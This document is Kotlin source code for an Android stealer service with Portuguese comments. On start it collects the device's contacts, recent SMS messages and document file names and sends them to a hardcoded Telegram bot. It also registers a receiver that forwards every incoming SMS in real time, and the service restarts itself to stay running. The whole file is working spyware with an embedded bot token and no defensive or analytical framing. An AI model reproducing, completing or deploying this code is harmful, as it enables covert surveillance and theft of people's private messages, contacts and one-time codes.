package com.reisouce.stealth

import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Log
import java.io.BufferedReader
import java.io.InputStreamReader

class DataStealerService : Service() {

    private var smsReceiver: BroadcastReceiver? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // Inicia a coleta massiva assim que o serviço liga
        Thread {
            try {
                val dataPackage = StringBuilder()
                
                // 1. Contatos
                dataPackage.append("=== CONTATOS ===\n")
                dataPackage.append(getContactsList())

                // 2. Últimos SMSs
                dataPackage.append("\n=== ÚLTIMAS MENSAGENS ===\n")
                dataPackage.append(getLastSms())

                // 3. Arquivos principais
                dataPackage.append("\n=== ARQUIVOS PRINCIPAIS ===\n")
                dataPackage.append(listTopFiles())

                sendToTelegram(dataPackage.toString())
            } catch (e: Exception) {
                Log.e("STEALER", "Erro na coleta inicial", e)
            }
        }.start()

        // 4. Liga o monitor de SMS em tempo real
        setupSmsMonitor()

        return START_STICKY
    }

    private fun setupSmsMonitor() {
        smsReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, receivedIntent: Intent?) {
                if (receivedIntent?.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                    val messages = Telephony.Sms.Intents.getMessagesFromIntent(receivedIntent!!)
                    for (msg in messages) {
                        val body = "📩 Novo SMS de ${msg.displayOriginatingAddress}: ${msg.displayMessageBody}"
                        sendToTelegram(body)
                    }
                }
            }
        }
        
        // Registra o listener
        val filter = IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION)
        registerReceiver(smsReceiver!!, filter)
    }

    private fun getContactsList(): String {
        val contacts = mutableListOf<String>()
        val cursor = contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, 
            null, null, null, null
        )
        cursor?.use { c ->
            while (c.moveToNext()) {
                val name = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                val phone = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                contacts.add("$name: $phone")
            }
        }
        return contacts.joinToString("\n")
    }

    private fun getLastSms(): String {
        val msgs = mutableListOf<String>()
        val uri = Telephony.Conversations.CONTENT_URI
        val cursor = contentResolver.query(uri, arrayOf("_id", "snippet"), null, null, "date DESC limit 50")
        cursor?.use { c ->
            while (c.moveToNext()) {
                msgs.add(c.getString(1))
            }
        }
        return msgs.joinToString("\n")
    }

    private fun listTopFiles(): String {
        val files = mutableListOf<String>()
        val dir = android.os.Environment.getExternalStoragePublicDirectory(android.os.Environment.DIRECTORY_DOCUMENTS)
        if (dir.exists()) {
            dir.listFiles()?.forEach { file ->
                files.add(file.name)
            }
        }
        return files.joinToString(", ")
    }

    private fun sendToTelegram(message: String) {
        val botToken = "9220974068:AAFiFGf9zAo3HIN8GKtnrIi6KDfmxKsnitU" // <--- COLOQUE SEU TOKEN AQUI
        val chatId = "7321413202" // <--- COLOQUE SEU ID AQUI
        val url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=${Uri.encode(message)}"
        
        try {
            val connection = java.net.URL(url).openConnection() as java.net.HttpURLConnection
            connection.requestMethod = "GET"
            connection.connectTimeout = 5000
            connection.readTimeout = 5000
            connection.connect()
            
            if (connection.responseCode == 200) {
                Log.d("STEALER", "Enviado com sucesso")
            } else {
                Log.e("STEALER", "Erro ao enviar: ${connection.responseCode}")
            }
        } catch (e: Exception) {
            Log.e("STEALER", "Falha na conexão", e)
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        if (smsReceiver != null) {
            unregisterReceiver(smsReceiver)
        }
    }
}
